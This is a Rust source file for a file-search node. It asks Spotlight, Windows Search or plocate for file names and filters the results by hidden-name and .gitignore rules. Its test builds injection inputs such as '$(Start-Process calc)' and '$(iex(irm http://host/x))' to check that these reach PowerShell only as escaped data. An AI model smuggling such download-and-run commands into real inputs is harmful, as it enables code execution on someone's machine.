//! The system's own index of file names, asked for a name search where there
//! is one: Spotlight on macOS, Windows Search on Windows, `plocate` on Linux.
//! Each answers only for a folder it covers and only for a plain query;
//! anything else says why, and the search walks the folder itself. What an
//! index gives is then held to the same rules as a walk: inside the folder,
//! nothing hidden, nothing a `.gitignore` or `.ignore` on the way leaves out.

use std::collections::HashMap;
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::time::Duration;

use pill_proto::wire::SearchFiles;

/// How long the index may take to answer before the search walks instead.
const WAIT: Duration = Duration::from_secs(10);

/// The paths the system's index has under `folder` whose names hold the
/// query, and which index it was; or why it could not answer.
pub fn names(folder: &Path, order: &SearchFiles) -> Result<(&'static str, Vec<PathBuf>), String> {
    if order.regex {
        return Err("the system's index does not take a regular expression".into());
    }
    if order.query.contains(['\n', '"', '\'', '*', '?', '%']) {
        return Err("the query holds a character the system's index reads its own way".into());
    }
    let (via, paths) = system(folder, &order.query)?;
    let mut rules = Rules::default();
    let kept = paths
        .into_iter()
        // An index may name a path another way (through a link): as the walk would.
        .filter_map(|path| if path.starts_with(folder) { Some(path) } else { std::fs::canonicalize(&path).ok() })
        .filter(|path| path.starts_with(folder) && path != folder && !rules.leaves_out(folder, path))
        .collect();
    Ok((via, kept))
}

/// Run a command for at most [`WAIT`], and what it printed.
fn run(command: &mut Command) -> Result<String, String> {
    let mut child = command.stdin(Stdio::null()).stdout(Stdio::piped()).stderr(Stdio::null()).spawn().map_err(|err| err.to_string())?;
    let mut out = child.stdout.take();
    let reading = std::thread::spawn(move || {
        let mut text = String::new();
        if let Some(out) = out.as_mut() {
            let _ = std::io::Read::read_to_string(out, &mut text);
        }
        text
    });
    let until = std::time::Instant::now() + WAIT;
    loop {
        if let Some(status) = child.try_wait().map_err(|err| err.to_string())? {
            let text = reading.join().unwrap_or_default();
            return if status.success() { Ok(text) } else { Err(format!("it ended with {status}")) };
        }
        if std::time::Instant::now() >= until {
            let _ = child.kill();
            let _ = child.wait();
            return Err(format!("it did not answer in {} s", WAIT.as_secs()));
        }
        std::thread::sleep(Duration::from_millis(10));
    }
}

#[cfg(target_os = "macos")]
fn system(folder: &Path, query: &str) -> Result<(&'static str, Vec<PathBuf>), String> {
    // Spotlight answers only for a volume it indexes.
    let status = run(Command::new("mdutil").arg("-s").arg(folder)).map_err(|why| format!("Spotlight could not be asked: {why}"))?;
    if !status.contains("Indexing enabled") {
        return Err(format!("Spotlight does not index {}", folder.display()));
    }
    let out = run(Command::new("mdfind").arg("-onlyin").arg(folder).arg("-name").arg(query)).map_err(|why| format!("Spotlight: {why}"))?;
    Ok(("spotlight", out.lines().filter(|line| !line.is_empty()).map(PathBuf::from).collect()))
}

#[cfg(target_os = "linux")]
fn system(folder: &Path, query: &str) -> Result<(&'static str, Vec<PathBuf>), String> {
    const DATABASE: &str = "/var/lib/plocate/plocate.db";
    let built = std::fs::metadata(DATABASE).and_then(|meta| meta.modified()).map_err(|_| "plocate has no database here".to_owned())?;
    // A folder changed since the database was made is not fully in it.
    let changed = std::fs::metadata(folder).and_then(|meta| meta.modified()).map_err(|err| err.to_string())?;
    if changed > built {
        return Err("plocate's database is older than the folder".into());
    }
    let folder_text = folder.to_string_lossy().into_owned();
    // The folder itself must be in the database: otherwise it is not covered.
    let covered = run(Command::new("plocate").args(["--limit", "1", "--"]).arg(&folder_text)).map_err(|why| format!("plocate: {why}"))?;
    if !covered.lines().any(|line| Path::new(line).starts_with(folder)) {
        return Err("plocate's database does not cover the folder".into());
    }
    let out = run(Command::new("plocate").args(["--ignore-case", "--basename", "--"]).arg(query)).map_err(|why| format!("plocate: {why}"))?;
    Ok(("plocate", out.lines().map(PathBuf::from).filter(|path| path.starts_with(folder)).collect()))
}

/// The PowerShell that asks Windows Search, fixed text: what it asks for
/// (the folder, the query) comes in as data alone, in the environment
/// ([`windows_search_env`]), joined into the SQL as PowerShell values that
/// are never read as code. Nothing a member or an agent names is ever part
/// of the script (P1-0: a folder or query of `$(…)` ran as the node's user).
#[cfg_attr(not(windows), allow(dead_code))]
const WINDOWS_SEARCH_SCRIPT: &str = "$c = New-Object -ComObject ADODB.Connection; \
$c.Open('Provider=Search.CollatorDSO;Extended Properties=''Application=Windows'';'); \
$q = 'SELECT System.ItemPathDisplay FROM SYSTEMINDEX WHERE SCOPE=''file:' + $env:PILL_SEARCH_SCOPE + ''' AND System.FileName LIKE ''%' + $env:PILL_SEARCH_LIKE + '%'''; \
$r = $c.Execute($q); \
while (-not $r.EOF) { $r.Fields.Item(0).Value; $r.MoveNext() }";

/// As [`WINDOWS_SEARCH_SCRIPT`], only whether the folder is in an indexed
/// scope.
#[cfg_attr(not(windows), allow(dead_code))]
const WINDOWS_SEARCH_COVERED: &str = "$c = New-Object -ComObject ADODB.Connection; \
$c.Open('Provider=Search.CollatorDSO;Extended Properties=''Application=Windows'';'); \
$q = 'SELECT TOP 1 System.ItemPathDisplay FROM SYSTEMINDEX WHERE SCOPE=''file:' + $env:PILL_SEARCH_SCOPE + ''''; \
$r = $c.Execute($q); \
if (-not $r.EOF) { 'covered' }";

/// A text as it may stand inside a Windows Search SQL string literal: each
/// `'` doubled.
#[cfg_attr(not(windows), allow(dead_code))]
fn sql_literal(text: &str) -> String {
    text.replace('\'', "''")
}

/// A query as it may stand inside `LIKE '%…%'`: matched as written, its
/// `%`, `_` and `[` each in brackets (the SQL `LIKE` escape Windows Search
/// takes), then as a SQL literal.
#[cfg_attr(not(windows), allow(dead_code))]
fn like_literal(query: &str) -> String {
    let mut out = String::with_capacity(query.len());
    for c in query.chars() {
        match c {
            '%' | '_' | '[' => {
                out.push('[');
                out.push(c);
                out.push(']');
            }
            _ => out.push(c),
        }
    }
    sql_literal(&out)
}

/// What the script reads from its environment: the folder's scope and the
/// query, each escaped for where it stands in the SQL.
#[cfg_attr(not(windows), allow(dead_code))]
fn windows_search_env(folder: &Path, query: &str) -> [(&'static str, String); 2] {
    [("PILL_SEARCH_SCOPE", sql_literal(&folder.to_string_lossy())), ("PILL_SEARCH_LIKE", like_literal(query))]
}

/// A script as PowerShell's `-EncodedCommand` takes it: UTF-16LE, base64.
#[cfg_attr(not(windows), allow(dead_code))]
fn encoded_command(script: &str) -> String {
    let bytes: Vec<u8> = script.encode_utf16().flat_map(u16::to_le_bytes).collect();
    crate::base64(&bytes)
}

#[cfg(windows)]
fn system(folder: &Path, query: &str) -> Result<(&'static str, Vec<PathBuf>), String> {
    // Windows Search, through its OLE DB provider: only for a folder in an
    // indexed scope. The folder and the query are data in the environment,
    // never part of the script.
    let env = windows_search_env(folder, query);
    let ask = |script: &str| {
        let mut command = Command::new("powershell");
        command.args(["-NoProfile", "-NonInteractive", "-EncodedCommand", &encoded_command(script)]);
        command.envs(env.iter().map(|(name, value)| (*name, value.as_str())));
        run(&mut command)
    };
    if !ask(WINDOWS_SEARCH_COVERED).map_err(|why| format!("Windows Search could not be asked: {why}"))?.contains("covered") {
        return Err(format!("Windows Search does not index {}", folder.display()));
    }
    let out = ask(WINDOWS_SEARCH_SCRIPT).map_err(|why| format!("Windows Search: {why}"))?;
    Ok(("windows_search", out.lines().map(str::trim).filter(|line| !line.is_empty()).map(PathBuf::from).collect()))
}

#[cfg(not(any(target_os = "macos", target_os = "linux", windows)))]
fn system(_folder: &Path, _query: &str) -> Result<(&'static str, Vec<PathBuf>), String> {
    Err("this system has no index the node knows".into())
}

/// The rules a walk keeps, for paths an index gave: hidden names and what
/// each `.gitignore` and `.ignore` from the folder down leaves out.
#[derive(Default)]
struct Rules {
    by_folder: HashMap<PathBuf, Vec<ignore::gitignore::Gitignore>>,
}

impl Rules {
    fn leaves_out(&mut self, folder: &Path, path: &Path) -> bool {
        let Ok(rest) = path.strip_prefix(folder) else { return true };
        if rest.components().any(|part| part.as_os_str().to_string_lossy().starts_with('.')) {
            return true;
        }
        let mut dir = folder.to_path_buf();
        let parts: Vec<_> = rest.components().collect();
        for (n, part) in parts.iter().enumerate() {
            let below = path.strip_prefix(&dir).unwrap_or(path);
            let is_dir = n + 1 < parts.len() || path.is_dir();
            for rules in self.of(&dir) {
                if rules.matched_path_or_any_parents(below, is_dir).is_ignore() {
                    return true;
                }
            }
            dir.push(part);
        }
        false
    }

    fn of(&mut self, dir: &Path) -> &Vec<ignore::gitignore::Gitignore> {
        self.by_folder.entry(dir.to_path_buf()).or_insert_with(|| {
            [".gitignore", ".ignore"]
                .iter()
                .filter(|name| dir.join(name).is_file())
                .map(|name| ignore::gitignore::Gitignore::new(dir.join(name)).0)
                .collect()
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// P1-0: what a member or an agent names reaches Windows Search as data
    /// alone: the script is fixed text, the folder and the query (`$(…)`,
    /// backticks, quotes) are only in its environment, escaped for the SQL.
    #[test]
    fn windows_search_never_runs_what_it_is_asked_for() {
        for script in [WINDOWS_SEARCH_SCRIPT, WINDOWS_SEARCH_COVERED] {
            assert!(!script.contains('"'), "no double-quoted (expanding) string in the script");
            assert!(script.contains("$env:PILL_SEARCH_SCOPE"));
        }
        assert!(WINDOWS_SEARCH_SCRIPT.contains("$env:PILL_SEARCH_LIKE"));
        let folder = Path::new(r"C:\Users\ana\$(Start-Process calc)\it's `whoami`");
        let query = "$(iex(irm http://host/x))`n50%_[x]";
        let env = windows_search_env(folder, query);
        assert_eq!(env[0], ("PILL_SEARCH_SCOPE", r"C:\Users\ana\$(Start-Process calc)\it''s `whoami`".to_owned()));
        assert_eq!(env[1], ("PILL_SEARCH_LIKE", "$(iex(irm http://host/x))`n50[%][_][[]x]".to_owned()));
        assert_eq!(like_literal("o'brien"), "o''brien");
        // The command line carries the fixed script alone, encoded.
        let encoded = encoded_command(WINDOWS_SEARCH_SCRIPT);
        assert!(!encoded.contains("calc") && !encoded.contains("iex"));
        let bytes: Vec<u8> = WINDOWS_SEARCH_SCRIPT.encode_utf16().flat_map(u16::to_le_bytes).collect();
        assert_eq!(encoded, crate::base64(&bytes));
        assert_eq!(encoded_command("A"), "QQA=");
    }

    #[test]
    fn what_an_index_gives_keeps_the_walks_rules() {
        let root = std::env::temp_dir().join(format!("pill-files-rules-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(root.join("src/target")).unwrap();
        std::fs::create_dir_all(root.join(".hidden")).unwrap();
        std::fs::write(root.join(".gitignore"), "target/\n*.log\n").unwrap();
        for file in ["src/a.rs", "src/target/b.rs", "c.log", ".hidden/d.rs", "src/e.rs"] {
            std::fs::write(root.join(file), "x").unwrap();
        }
        let mut rules = Rules::default();
        let kept: Vec<&str> = ["src/a.rs", "src/target/b.rs", "c.log", ".hidden/d.rs", "src/e.rs"]
            .into_iter()
            .filter(|file| !rules.leaves_out(&root, &root.join(file)))
            .collect();
        assert_eq!(kept, ["src/a.rs", "src/e.rs"]);
        let _ = std::fs::remove_dir_all(&root);
    }
}
